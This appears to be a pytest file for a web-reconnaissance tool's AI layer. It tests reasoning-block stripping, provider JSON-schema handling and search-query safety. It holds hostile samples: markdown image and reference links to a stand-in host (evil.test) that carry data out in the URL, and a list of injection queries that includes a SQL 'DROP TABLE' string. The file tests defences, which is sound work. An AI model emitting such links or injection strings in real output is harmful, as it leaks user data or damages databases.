"""AI layer hardening: reasoning-block stripping, image-exfiltration via reference links, structured-output
schemas the hosted APIs accept, Anthropic ``schema_enforcement_failed``, answer length bounds, and FTS
query safety. Mock transports below emulate the documented wire protocols; no network access."""

from __future__ import annotations

import json
import random

import httpx
import pytest

from webcheck_pro.ai import AIService, Message
from webcheck_pro.ai.errors import AIInvalidOutput
from webcheck_pro.ai.jsonutil import parse_and_validate, parse_json_object, provider_schema, strip_reasoning, validate
from webcheck_pro.ai.safety import sanitize_output
from webcheck_pro.ai.entities import LLM_SCHEMA
from webcheck_pro.ai.service import AIService as _Svc


# ------------------------------------------------------------ reasoning --
def test_strip_reasoning_only_removes_leading_blocks():
    assert strip_reasoning('<think>plan [9]</think>\n{"a": 1}').strip() == '{"a": 1}'
    assert strip_reasoning("<THINKING>x</THINKING><reasoning>y</reasoning>ok").strip() == "ok"
    assert strip_reasoning("answer <think>kept</think>") == "answer <think>kept</think>"
    assert strip_reasoning("<think>never closed") == ""
    assert strip_reasoning("") == ""


def test_parse_json_after_reasoning_block():
    assert parse_json_object('<think>\nLet me think {"x": 0}\n</think>\n```json\n{"x": 1}\n```') == {"x": 1}
    with pytest.raises(AIInvalidOutput):
        parse_json_object('<think>{"x": 1}')          # never reached the answer


def test_sanitize_output_drops_reasoning_and_reference_images():
    out = sanitize_output("<think>secret plan</think>Acme runs nginx [1]. ![x][r]\n\n[r]: https://evil.test/?d=k\n"
                          "![y](<https://evil.test/a b>)")
    assert "secret plan" not in out and "Acme runs nginx [1]." in out
    assert "![" not in out
    assert "[r]:" not in out                              # no live reference definition left


def test_sanitize_output_reference_definition_growth_is_linear():
    import time
    for n in (2_000, 20_000):
        t0 = time.perf_counter()
        sanitize_output("[a]: " + "h" * n + " " + "x" * n)
        dt = time.perf_counter() - t0
        assert dt < 1.0


# --------------------------------------------------------- remote schema --
def test_provider_schema_strips_unsupported_keywords_and_closes_objects():
    remote = provider_schema(LLM_SCHEMA, "anthropic")
    dumped = json.dumps(remote)
    for kw in ("maxItems", "maxLength", "minLength", "minimum"):
        assert kw not in dumped
    assert remote["additionalProperties"] is False
    assert remote["properties"]["entities"]["items"]["additionalProperties"] is False
    assert provider_schema(LLM_SCHEMA, "openai") is not None
    # the local validator still enforces what was stripped
    assert validate({"entities": [{"type": "domain", "value": "x" * 301, "role": ""}]}, LLM_SCHEMA)


def test_provider_schema_open_maps_and_optional_props():
    assert provider_schema(_Svc.NL_SCHEMA, "anthropic") is None          # filters is an open map
    assert provider_schema(_Svc.FC_SCHEMA, "anthropic") is not None
    opt = {"type": "object", "additionalProperties": False, "required": ["a"],
           "properties": {"a": {"type": "string"}, "b": {"type": "string"}}}
    assert provider_schema(opt, "anthropic") is not None
    assert provider_schema(opt, "openai") is None                       # strict needs all required


# ------------------------------------------------------------ providers --
@pytest.fixture
def make_platform(tmp_path):
    from webcheck_pro.platform.services import Platform
    made = []

    def factory(handler, **kw):
        p = Platform.for_testing(tmp_path / f"p{len(made)}", transport=httpx.MockTransport(handler),
                                 load_plugins=False, migrate=False, **kw)
        import webcheck_pro.ai as ai
        ai.register(p)
        p.migrate()
        p.ready()
        made.append(p)
        return p
    yield factory
    for p in made:
        p.close()


def _anthropic(make_platform, handler, model="claude-opus-5-6"):
    p = make_platform(handler, ai__provider="anthropic", ai__model=model, ai__allow_cloud=True)
    p.secrets.set("ai.anthropic_api_key", "sk-ant-test")
    return AIService(p)


def test_anthropic_sends_supported_schema_and_fallbacks_for_5_6(make_platform):
    seen = {}

    def h(r):
        seen["body"], seen["headers"] = json.loads(r.content), dict(r.headers)
        return httpx.Response(200, json={"type": "message", "model": "claude-opus-5-6", "stop_reason": "end_turn",
                                         "content": [{"type": "text", "text": '{"entities": []}'}],
                                         "usage": {"input_tokens": 3, "output_tokens": 2}})
    svc = _anthropic(make_platform, h)
    res = svc.provider().chat([Message("user", "q")], json_schema=LLM_SCHEMA)
    assert parse_and_validate(res.text, LLM_SCHEMA) == {"entities": []}
    fmt = seen["body"]["output_config"]["format"]
    assert fmt["type"] == "json_schema" and "maxItems" not in json.dumps(fmt)
    assert seen["body"]["fallbacks"] == "default"
    assert seen["headers"]["anthropic-beta"] == "server-side-fallback-2026-07-01"
    assert "temperature" not in seen["body"]


def test_anthropic_open_map_schema_is_not_sent(make_platform):
    seen = {}

    def h(r):
        seen["body"] = json.loads(r.content)
        return httpx.Response(200, json={"type": "message", "stop_reason": "end_turn",
                                         "content": [{"type": "text", "text": "{}"}], "usage": {}})
    _anthropic(make_platform, h).provider().chat([Message("user", "q")], json_schema=_Svc.NL_SCHEMA)
    assert "format" not in seen["body"].get("output_config", {})


def test_anthropic_schema_enforcement_failed_is_discarded(make_platform):
    def h(r):
        return httpx.Response(200, json={"type": "message", "stop_reason": "schema_enforcement_failed",
                                         "content": [{"type": "text", "text": '{"entities": [{"ty'}],
                                         "usage": {"input_tokens": 3, "output_tokens": 2}})
    with pytest.raises(AIInvalidOutput, match="schema_enforcement_failed"):
        _anthropic(make_platform, h).provider().chat([Message("user", "q")], json_schema=LLM_SCHEMA)


def test_anthropic_schema_enforcement_failed_in_stream(make_platform):
    evs = [{"type": "message_start", "message": {"model": "claude-opus-5-6", "usage": {"input_tokens": 1}}},
           {"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": '{"a'}},
           {"type": "message_delta", "delta": {"stop_reason": "schema_enforcement_failed"}, "usage": {"output_tokens": 1}},
           {"type": "message_stop"}]
    sse = "".join(f"event: {e['type']}\ndata: {json.dumps(e)}\n\n" for e in evs).encode()
    svc = _anthropic(make_platform, lambda r: httpx.Response(200, content=sse,
                                                             headers={"content-type": "text/event-stream"}))
    with pytest.raises(AIInvalidOutput):
        svc.provider().chat([Message("user", "q")], stream=True, json_schema=LLM_SCHEMA)


def test_openai_cloud_strict_schema_only_when_expressible(make_platform):
    bodies = []

    def h(r):
        bodies.append(json.loads(r.content))
        return httpx.Response(200, json={"model": "m", "choices": [{"index": 0, "finish_reason": "stop",
                                                                    "message": {"role": "assistant", "content": "{}"}}],
                                         "usage": {}})
    p = make_platform(h, ai__provider="openai", ai__model="gpt-test", ai__allow_cloud=True)
    p.secrets.set("ai.openai_api_key", "sk-test-0000000000000000")
    prov = AIService(p).provider()
    prov.chat([Message("user", "q")], json_schema=LLM_SCHEMA)
    prov.chat([Message("user", "q")], json_schema=_Svc.NL_SCHEMA)
    rf = bodies[0]["response_format"]["json_schema"]
    assert rf["strict"] is True and "maxLength" not in json.dumps(rf)
    assert "response_format" not in bodies[1]


def test_nl_query_retries_after_provider_schema_failure(make_platform):
    calls = []

    def h(r):
        calls.append(1)
        if len(calls) == 1:
            return httpx.Response(200, json={"type": "message", "stop_reason": "schema_enforcement_failed",
                                             "content": [], "usage": {}})
        return httpx.Response(200, json={"type": "message", "stop_reason": "end_turn", "usage": {},
                                         "content": [{"type": "text", "text": json.dumps(
                                             {"query": "nginx", "namespaces": [], "filters": {},
                                              "explanation": "x"})}]})
    out = _anthropic(make_platform, h).nl_to_query("servers running nginx", execute=False)
    assert out["query"] == "nginx" and len(calls) == 2


def test_default_anthropic_model_is_current(make_platform):
    p = make_platform(lambda r: httpx.Response(404), ai__provider="anthropic", ai__model="", ai__allow_cloud=True)
    p.secrets.set("ai.anthropic_api_key", "sk-ant-test")
    assert AIService(p).provider().model == "claude-opus-5-6"


def test_max_words_is_bounded(make_platform):
    seen = {}

    def h(r):
        body = json.loads(r.content)
        seen["system"] = body["messages"][0]["content"] if body["messages"][0]["role"] == "system" else ""
        return httpx.Response(200, json={"model": "m", "message": {"role": "assistant", "content": "Insufficient "
                                         "evidence: none"}, "done": True, "done_reason": "stop"})
    p = make_platform(h, ai__provider="ollama", ai__model="llama3.1")
    p.search.index("crawl", "d1", title="Acme", body="Acme runs nginx on its web servers.", fields={})
    svc = AIService(p)
    svc.ask("what does acme run", max_words=10_000_000)
    assert "at most 2000 words" in seen["system"]
    with pytest.raises(ValueError):
        svc.ask("what does acme run", max_words="lots")


# -------------------------------------------------- search query safety --
@pytest.fixture
def analysis(tmp_path):
    from webcheck_pro.analysis import Record, get_service, register
    from webcheck_pro.platform.services import Platform
    p = Platform.for_testing(tmp_path / "an", migrate=False)
    register(p)
    p.migrate()
    p.ready()
    svc = get_service(p)
    svc.ingest([Record("organisation", "k1", "Acme Widgets Ltd", {"name": "Acme Widgets Ltd", "country": "GB"},
                       source="manual"),
                Record("organisation", "k2", "Zeta NEAR GmbH", {"name": "Zeta", "country": "DE"}, source="manual")],
               actor="t")
    yield svc
    p.close()


HOSTILE = ['NEAR(acme zeta)', 'acme NEAR zeta', '"a" NEAR "b"', 'a-b:x', 'a.b:x', 'rowid:1', 'search_fts:x',
           '^acme', '"acme', "'; DROP TABLE search_documents;--", '*', '**', 'title:ac*', '"*"', 'title:"^ acme"',
           'name:%', 'name:_*', 'ac%*', '\\"', 'col:"x"', 'x:(a b)', 'a:b:c', '{a}', 'title:NEAR', 'NEAR',
           '日本*', '\u200b', 'acme~5', '"acme widgets"~3', 'x' * 3000, '(' * 40 + 'a' + ')' * 40]


def test_hostile_queries_never_reach_the_engine_as_syntax(analysis):
    from webcheck_pro.analysis.query import QueryError
    for q in HOSTILE:
        try:
            analysis.search(q)
        except QueryError:
            pass
    rnd = random.Random(14)
    alphabet = 'ab "()*:-~^+!{}[]\'\\%_.,NORAT\u00e9'
    for _ in range(1500):
        q = "".join(rnd.choice(alphabet) for _ in range(rnd.randint(1, 14)))
        try:
            analysis.search(q)
        except QueryError:
            pass
    # the FTS5 keyword NEAR inside user text is a word, not an operator
    assert [r["title"] for r in analysis.search("NEAR")["results"]] == ["Zeta NEAR GmbH"]
